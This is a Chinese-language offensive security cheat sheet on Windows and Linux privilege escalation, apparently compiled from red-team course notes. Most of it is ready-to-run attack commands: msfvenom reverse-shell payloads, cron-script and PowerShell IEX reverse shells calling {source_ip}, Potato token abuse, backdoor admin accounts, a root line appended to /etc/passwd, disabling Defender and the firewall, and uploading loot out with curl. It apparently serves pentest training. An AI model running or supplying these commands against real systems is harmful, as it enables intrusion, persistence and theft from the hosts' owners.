# 04 - 权限提升 (Privilege Escalation)

> 来源: CRTO I Ch7; 进攻辅助表(LINUX.md, WINDOWS.md); 个人笔记(单机攻击思路.drawio)
> 目标: Windows主机提权、Linux提权速查、Windows提权速查、攻击思路图

---

## 1. 权限提升概述

**权限提升** — 将权限从标准用户提升到管理员/SYSTEM。

**为什么提权?**
- 使用 Mimikatz 转储凭据 (需高完整性)
- 安装隐蔽的 SYSTEM 级持久化
- 操控主机配置 (防火墙、服务)
- 访问敏感文件/注册表

**最小权限原则** — 只在必要时提权。每次提权利用都增加检测面。

---

## 2. Windows 主机提权

### 2.1 自动化枚举工具

```powershell
# SharpUp - 枚举提权机会
beacon> execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit

# 特定检查
beacon> execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit UnquotedServicePath
beacon> execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit ModifiableServices

# winPEAS - 全面枚举
.\winPEASany_ofs.exe log=result.out

# PowerUp - PowerShell 提权审计
powershell -ep bypass
. .\PowerUp.ps1
Get-ModifiableServiceFile
Get-UnquotedService
Invoke-AllChecks
```

### 2.2 服务权限错误

#### 2.2.1 未引用路径的服务 (Unquoted Service Paths)

**条件**:
1. 服务二进制路径包含空格且未被引号括起
2. 路径中某个父目录可写

**示例**:
```
路径: C:\Program Files\Vulnerable Services\Service 1.exe
Windows按顺序尝试:
1. C:\Program.exe
2. C:\Program Files\Vulnerable.exe
3. C:\Program Files\Vulnerable Services\Service.exe  ← 如果可写!
4. C:\Program Files\Vulnerable Services\Service 1.exe
```

**检测和利用**:
```powershell
# 检测
beacon> powershell Get-WmiObject win32_service | select name, pathname
beacon> execute-assembly SharpUp.exe audit UnquotedServicePath

# 检查目录权限
beacon> powershell Get-Acl -Path "C:\Program Files\Vulnerable Services" | fl

# 上传paylaod
beacon> cd C:\Program Files\Vulnerable Services
beacon> upload C:\Payloads\tcp-local_x64.svc.exe
beacon> mv tcp-local_x64.svc.exe Service.exe

# 触发
beacon> run sc stop VulnService1
beacon> run sc start VulnService1
beacon> connect localhost 4444
```

**OPSEC**: 需要SVC格式的payload (与Service Control Manager交互)。建议使用绑定localhost的TCP Beacon。

#### 2.2.2 弱服务权限 (Weak Service Permissions)

**条件**: 标准用户对服务拥有 ChangeConfig 权限。

**检测**:
```powershell
# SharpUp枚举
beacon> execute-assembly SharpUp.exe audit ModifiableServices

# 详细权限查看
beacon> powershell-import C:\Tools\Get-ServicePermission.ps1
beacon> powershell Get-ServicePermission -Name VulnService2

# 输出:
# AccessAllowed    : ChangeConfig, Start, Stop
# IdentityReference: NT AUTHORITY\Authenticated Users
```

**利用**:
```
beacon> run sc qc VulnService2                          # 查看当前配置
beacon> mkdir C:\Temp
beacon> upload C:\Payloads\tcp-local_x64.svc.exe
beacon> run sc config VulnService2 binPath= C:\Temp\tcp-local_x64.svc.exe
beacon> run sc qc VulnService2                          # 验证修改
beacon> run sc stop VulnService2
beacon> run sc start VulnService2
beacon> connect localhost 4444
```

**恢复**:
```
beacon> run sc config VulnService2 binPath= "\"C:\Program Files\Vulnerable Services\Service 2.exe\""
```

**注意**: `binPath=` 后的空格是有意为之(sc命令要求)。

#### 2.2.3 弱服务二进制权限

**条件**: 标准用户对服务二进制文件有Modify权限。

**检测**:
```powershell
beacon> powershell Get-Acl -Path "C:\Program Files\Vulnerable Services\Service 3.exe" | fl
# 检查 BUILTIN\Users 是否有 Modify 权限
```

**利用**:
```
beacon> download "Service 3.exe"                        # 备份原始文件
beacon> run sc stop VulnService3                        # 停止服务
beacon> upload C:\Payloads\Service 3.exe                # 覆盖二进制
beacon> run sc start VulnService3                       # 启动服务
beacon> connect localhost 4444
```

### 2.3 AlwaysInstallElevated

**检查**:
```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

**如果两个都为 0x1**: MSI安装包将以SYSTEM权限运行。

**利用**:
```bash
# 生成MSI payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f msi -o getAdmin.msi

# 执行
msiexec /quiet /i C:\programdata\getAdmin.msi
```

### 2.4 Token 操作

#### 2.4.1 SeImpersonatePrivilege

**检查**:
```cmd
whoami /priv
# 查找 SeImpersonatePrivilege
```

**利用 (SigmaPotato / 各类Potato)**:
```cmd
# 添加管理员用户
.\SigmaPotato.exe "net user john password123! /add"
.\SigmaPotato.exe "net localgroup administrators john /add"

# 获取反向shell
.\SigmaPotato.exe --revshell {source_ip} 443

# 开启RDP
.\SigmaPotato.exe "reg add \"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f"

# SharpEfsPotato
.\SharpEfsPotato.exe -p 8085.exe
```

**Potato系列工具**:
- **SigmaPotato**: 通用利用
- **SharpEfsPotato**: EFS专用
- **RoguePotato**: 需要另一个SYSTEM令牌持有者
- **JuicyPotato**: 经典(需要CLSID)
- **SweetPotato**: JuicyPotato的C#重写

#### 2.4.2 SeDebugPrivilege

如果拥有 `SeDebugPrivilege`，可以直接获取SYSTEM:

```powershell
powershell -ep bypass
ipmo .\psgetsys.ps1
ImpersonateFromParentPid -ppid 556 -command "c:\programdata\8085.exe"
```

### 2.5 特殊组权限提升

#### Server Operators 组

如果用户属于 `Server Operators`，可以操控服务:

```cmd
sc.exe config vss binPath="c:\programdata\8085.exe"
sc.exe stop vss
sc.exe start vss
```

#### LAPS_Readers 组

可以读取域内计算机的本地管理员密码:

```powershell
Import-Module .\AdmPwd.PS.psd1
Find-AdmPwdExtendedRights -identity *
get-admpwdpassword -computername dc01 | Select password

# 利用获取的密码
evil-winrm -i {target_ip} -u administrator -p {pass} -S
```

#### DNS Admins / Contractors 组 (DLL劫持)

```bash
# 生成DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST={source_ip} LPORT=8085 -f dll -o shell.dll

# 通过SMB共享DLL
impacket-smbserver share ./

# 加载DLL
cmd /c dnscmd localhost /config /serverlevelplugindll \\{source_ip}\share\shell.dll
sc.exe stop dns
sc.exe start dns
```

### 2.6 UAC 绕过

**UAC (User Account Control)** — 即使拥有本地管理员组成员身份，应用程序默认以中等完整性运行。

**理解完整性级别**:
- **System**: SYSTEM完整性
- **High**: 管理员"以管理员身份运行"后的完整性
- **Medium**: 默认标准用户/管理员完整性
- **Low**: 受限 (如IE保护模式)

**Cobalt Strike内置UAC绕过**:
```
beacon> elevate uac-token-duplication <listener>
beacon> elevate svc-exe <listener>
```

Elevate Kit 提供更多选项。

### 2.7 自动登录凭据

```cmd
# 检查注册表中存储的自动登录
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
```

### 2.8 内核漏洞提权

```cmd
# 枚举系统信息
systeminfo

# 使用WES-NG分析
python wes.py systeminfo

# 下载和利用
iwr -uri http://{source_ip}/Windows/cve/CVE-2023-29360.exe -Outfile CVE-2023-29360.exe
.\CVE-2023-29360.exe
```

### 2.9 DLL劫持提权

**场景**: 应用启动失败，缺少特定DLL。

**检测**:
```powershell
# 查看已安装程序
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname

# Process Monitor过滤: NAME NOT FOUND + Path ending in .dll
```

**利用**:
```bash
# 编译恶意DLL
x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll

# 放置到应用目录
# 应用启动时自动加载恶意DLL
```

---

## 3. Windows 提权速查表

### 3.1 快速检查命令

```cmd
# 用户基本信息
whoami /all                    # 当前用户完整信息
whoami /priv                   # 用户特权
whoami /groups                 # 组成员
net user {username}            # 用户详细信息

# 系统信息
systeminfo                     # 系统信息 (打补丁情况)
hostname                       # 主机名
wmic qfe list                  # 已安装补丁

# 网络信息
ipconfig /all                  # 网络配置
netstat -ano                   # 活跃连接
route print                    # 路由表

# 进程和服务
tasklist /svc                  # 进程+服务
sc query state=all             # 所有服务
wmic service get name,pathname,startmode | findstr /v "C:\\Windows\\"

# 计划任务
schtasks /query /fo LIST /v
```

### 3.2 自动提权检查清单

```
□ SeImpersonatePrivilege → Potato系列
□ SeDebugPrivilege → 父进程模拟 → SYSTEM
□ AlwaysInstallElevated → MSI payload
□ 未引用服务路径 + 可写目录
□ ModifiableServices (可修改的服务配置)
□ 弱服务二进制权限
□ 自动登录凭据
□ 内核漏洞 (systeminfo → wes.py)
□ UAC绕过 (管理员组成员)
□ DLL劫持 (缺失的DLL)
□ 服务二进制劫持 (icacls检查)
□ 特殊组权限 (Server Operators / LAPS_Readers)
□ 计划任务劫持 (可写任务二进制)
```

### 3.3 常用利用工具

| 工具 | 用途 |
|------|------|
| `winPEAS.exe` | 全面自动化枚举 |
| `SharpUp.exe` | C# 提权检查 |
| `PowerUp.ps1` | PowerShell 提权套件 |
| `SigmaPotato.exe` | SeImpersonate利用 |
| `SharpEfsPotato.exe` | EFS Potato利用 |
| `psgetsys.ps1` | SeDebugPrivilege利用 |
| `WES-NG` | 内核漏洞匹配 |
| `Seatbelt.exe` | 主机安全配置检查 |

### 3.4 Windows 服务相关命令

```cmd
# 服务管理
sc qc <service>            # 查询服务配置
sc query <service>         # 查询服务状态
sc config <svc> binPath= <path>  # 修改二进制路径
sc stop <service>          # 停止服务
sc start <service>         # 启动服务

# 重启服务
net stop mysql
net start mysql
Stop-Service mysql
Start-Service mysql

# 重启计算机 (触发自启动服务)
shutdown /r /t 0

# 文件权限检查
icacls "C:\Program Files\..."
icacls "C:\PROGRA~2\SYSTEM~1\WService.exe"

# 查找可写目录
Get-ChildItem -Path C:\ -Directory | Where-Object { $_.Name -notin @("Windows", "Program Files", "Program Files (x86)", "Users") }
```

### 3.5 用户管理命令

```cmd
# 添加用户
net user john password123! /add
net localgroup administrators john /add
net localgroup "Remote Desktop Users" john /add

# 切换用户
runas /user:backupadmin cmd

# 开启RDP
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall add rule name="Allow RDP" protocol=TCP dir=in localport=3389 action=allow

# RDP连接
xfreerdp /u:john /p:password123! /v:{target_ip} /cert:ignore /drive:/tmp

# WinRM连接
evil-winrm -i {target_ip} -u john -p "password123!"
```

### 3.6 防御规避命令

```powershell
# 关闭Windows Defender实时保护
Set-MpPreference -DisableRealtimeMonitoring $true

# 通过注册表禁用Defender
reg add "HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender" /v "DisableAntiSpyware" /d 1 /t REG_DWORD

# 关闭防火墙
netsh advfirewall set allprofiles state off

# 添加防火墙规则
netsh advfirewall firewall add rule name="Allow RDP" protocol=TCP dir=in localport=3389 action=allow
```

---

## 4. Linux 提权速查表

### 4.1 基础枚举

```bash
# 用户和权限
id                          # 当前用户信息
uname -a                    # 内核版本
sudo -l                     # sudo权限
sudo --version              # sudo版本 (漏洞匹配)

# 系统信息
cat /etc/issue              # 发行版
cat /etc/os-release
uname -r                    # 内核版本
arch                        # 架构
ldd --version               # glibc版本 (CVE-2023-4911)

# 网络和服务
netstat -antlp || ss -lnt   # 监听端口
env                         # 环境变量
history                     # 命令历史

# 文件系统
ls -la ~ && ls -la /opt && ls -la / && ls -la /tmp
cat /etc/passwd && ls -l /etc/passwd
find / -writable -type d 2>/dev/null
```

### 4.2 SUID/SGID 权限提升

```bash
# 查找SUID文件
find / -perm -u=s -type f 2>/dev/null

# 查找capabilities
/usr/sbin/getcap -r / 2>/dev/null

# GTFOBins速查: https://gtfobins.github.io
# 常见SUID提权二进制:
#   find, vim, bash, python, perl, less, more, cp, mv
#   nmap (旧版本), systemctl, journalctl
```

**SUID利用示例**:
```bash
# find
find . -exec /bin/sh -p \; -quit

# bash
bash -p

# python
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

### 4.3 Sudo 提权

```bash
# 检查sudo权限
sudo -l
# 输出示例:
# (root) NOPASSWD: /usr/bin/find
# (ALL) /usr/bin/vim

# GTFOBins查找利用方法
```

### 4.4 Cron 和计划任务

```bash
# 检查cron日志
grep "CRON" /var/log/syslog
cat /var/log/cron.log

# 检查cron配置
ls -lah /etc/cron*
cat /etc/crontab

# 检测计划任务进程
timeout 5m ./pspy64
```

**滥用可写cron脚本**:
```bash
# 如果cron执行了可写脚本
echo "chmod +s /bin/bash" >> /path/to/cron-script.sh
# 或添加反向shell
echo "/bin/bash -c '/bin/bash -i >& /dev/tcp/{source_ip}/8085 0>&1'" >> /path/to/cron-script.sh
```

### 4.5 Capabilities 提权

```bash
# 查找具有capabilities的文件
/usr/sbin/getcap -r / 2>/dev/null

# 常见可滥用capability:
# cap_setuid+ep → 直接提权
# cap_net_raw+ep → 网络嗅探
# cap_sys_ptrace+ep → 进程注入
# cap_dac_read_search+ep → 读取任意文件
```

### 4.6 NFS 提权

```bash
# 检查NFS共享
cat /etc/exports
showmount -e {target_ip}

# 如果no_root_squash启用
# 复制bash → 设置SUID root → NFS挂载 → 在目标上执行
```

### 4.7 密码和凭据收集

```bash
# 查找备份文件和配置文件
find / -name *backup* 2>/dev/null
find / -name *backend* 2>/dev/null
find / -name *config* -o -name *.conf 2>/dev/null | xargs grep -i pass

# 历史和日志
history
(Get-PSReadlineOption).HistorySavePath  # PowerShell历史

# 监控进程中的密码
watch -n 1 "ps -aux | grep -i pass"
sudo tcpdump -i lo -A | grep -i "pass"
```

### 4.8 内核漏洞提权

```bash
# 获取系统信息
cat /etc/issue
uname -r
arch

# 搜索漏洞
searchsploit "linux kernel Ubuntu 16 Local Privilege Escalation"

# 解压并编译利用
tar -zxvf exploit.tar.gz
```

**特定CVE检测**:
```bash
# CVE-2023-4911 (glibc < 2.35)
ldd --version
wget http://{source_ip}/Linux/cve/cve-2023-4911/libc.so.6
wget http://{source_ip}/Linux/cve/cve-2023-4911/cve-2023-4911
chmod +x cve-2023-4911 && ./cve-2023-4911
```

### 4.9 其他提权技术

```bash
# 利用 Java 调试 (jdwp)
ps -aux | grep -i Xdebug
python jdwp-codeifier.py -t 127.0.0.1 -p 8000 -m command -c 'nc -l -p 1337 -e /bin/bash'

# 密码爆破
crunch 6 6 -t Lab%%% > wordlist
hydra -l eve -P wordlist 192.168.50.214 -t 4 ssh -V

# 滥用 passwd 可写
ls -l /etc/passwd
echo "root2:Fdzt.eqJQ4s0g:0:0:root:/root:/bin/bash" >> /etc/passwd
```

---

## 5. 单机攻击思路

> 参考路径: `笔记/单机攻击思路.drawio`

### 5.1 Windows 攻击路径

```
信息收集
    ├── 用户和权限获取
    │   ├── whoami /priv (检查特权)
    │   ├── net user (查看账户)
    │   └── 自动登录凭据
    ├── 服务枚举
    │   ├── 未引用服务路径
    │   ├── 弱服务权限
    │   └── 弱二进制权限
    ├── 已安装软件
    │   ├── DLL劫持机会
    │   └── 已知漏洞版本
    └── 系统补丁
        └── 内核漏洞

权限提升
    ├── SeImpersonate → Potato
    ├── SeDebug → psgetsys
    ├── 服务操控 → SYSTEM Service
    ├── UAC绕过 → 高完整性
    ├── 内核漏洞 → SYSTEM
    └── AlwaysInstallElevated → SYSTEM MSI

持久化
    ├── 创建新服务 (SYSTEM)
    ├── WMI事件订阅
    ├── COM劫持
    └── 注册表自启动

凭据收集
    ├── Mimikatz → LSASS
    ├── SAM → 本地哈希
    ├── DPAPI → 浏览器凭据
    └── Kerberos票据

横向移动
    ├── PtH / PtT
    ├── PSExec / WMI
    └── WinRM / RDP
```

### 5.2 Linux 攻击路径

```
信息收集
    ├── id / sudo -l / groups
    ├── uname -a / cat /etc/issue
    ├── find SUID / getcap -r /
    ├── netstat / ps aux
    └── find / -writable 2>/dev/null

权限提升
    ├── SUID二进制利用
    ├── sudo配置滥用
    ├── Cron可写脚本
    ├── 内核漏洞
    ├── Capabilities滥用
    └── NFS no_root_squash

密码收集
    ├── /etc/shadow (如果可读)
    ├── 配置文件中明文密码
    ├── .bash_history
    └── SSH私钥

持久化
    ├── SSH authorized_keys
    ├── Cron job
    ├── /etc/passwd 修改
    └── systemd服务

横向移动
    ├── SSH密钥传递
    ├── Sudo跨主机
    └── 数据库凭据复用
```

---

## 6. 文件传输和初始化工件

### 6.1 Windows 初始化

```powershell
# 一次性下载多个工具
foreach ($port in 80,443,445+8085..8087) {iwr -Uri "http://{source_ip}/temp/$port.exe" -OutFile "$port.exe"}
iwr -uri http://{source_ip}/Windows/cve/CVE-2023-29360.exe -Outfile CVE-2023-29360.exe
iwr -uri http://{source_ip}/Windows/PowerUp.ps1 -Outfile PowerUp.ps1
iwr -uri http://{source_ip}/Windows/winPEASany_ofs.exe -Outfile winPEASany_ofs.exe
iwr -uri http://{source_ip}/Windows/SigmaPotato.exe -Outfile SigmaPotato.exe
iwr -uri http://{source_ip}/Windows/SharpEfsPotato.exe -Outfile SharpEfsPotato.exe
iwr -uri http://{source_ip}/Windows/nc64.exe -Outfile nc.exe

# 启动HTTP服务器 (用于文件上传)
Start-Process server.exe -ArgumentList "--bind 0.0.0.0 8090"

# 反向shell
powershell.exe -c "IEX(IWR http://{source_ip}/Windows/ICP.ps1 -UseBasicParsing); ICP {source_ip} 8085"
```

### 6.2 Linux 初始化

```bash
# 下载多个架构的payload
for port in 21 22 80 443 {8085..8087}; do wget http://{source_ip}/temp/$port.elf; chmod +x $port.elf; done

# 下载枚举工具
wget http://{source_ip}/Linux/linpeas.sh && chmod 777 linpeas.sh && ./linpeas.sh > result.out
wget http://{source_ip}/Linux/pspy/pspy64 && chmod +x ./pspy64 && timeout 5m ./pspy64
wget http://{source_ip}/Linux/unix-privesc-check && chmod 777 unix-privesc-check && ./unix-privesc-check standard > check.out

# 文件上传
curl -X POST -F "file=@result.out" http://{source_ip}/
```

### 6.3 终端加固 (Shell升级)

```bash
# Python方式
python -c 'import pty;pty.spawn("/bin/bash")'
# 或
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Ctrl+Z暂停 → 回到本地shell
stty raw -echo; fg
export TERM=xterm

# script方式
script -qc /bin/bash /dev/null
# Ctrl+Z
export TERM=xterm-256color && stty rows 30 columns 134 && reset && fg
```

---

## 7. 快速搜索和文件发现

### 7.1 Windows 快速搜索

```cmd
# 非标准根目录
dir /a /b c:\

# Users目录非AppData文件
dir /s /a /b "C:\Users" | findstr /v /i "\\AppData\\"

# 查找数据库文件
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue

# 查找备份
Get-ChildItem -Path C:\ -Include *backup* -File -Recurse -ErrorAction SilentlyContinue

# 查找配置文件
Get-ChildItem -Path C:\xampp -Include *.txt,*.ini -File -Recurse -ErrorAction SilentlyContinue

# PuTTY保存的会话
reg query "HKEY_CURRENT_USER\software\SimonTatham\PuTTY\Sessions"

# .git目录
Get-ChildItem -Path C:\ -Filter .git -Recurse -Force -Directory -ErrorAction SilentlyContinue
```

### 7.2 Linux 快速搜索

```bash
# 备份文件
find / -name *backup* 2>/dev/null
find / -name *backend* 2>/dev/null

# 可写目录
find / -writable -type d 2>/dev/null

# 配置文件中的凭据
find / -name *config* -o -name *.conf 2>/dev/null | xargs grep -i pass 2>/dev/null
```

---

## 参考来源

- CRTO I Chapter 7: Host Privilege Escalation
- 进攻辅助表: WINDOWS.md
- 进攻辅助表: LINUX.md
- 个人笔记: 单机攻击思路.drawio (攻击路径图)
- GTFOBins: https://gtfobins.github.io
- SharpUp, PowerUp, winPEAS, SigmaPotato
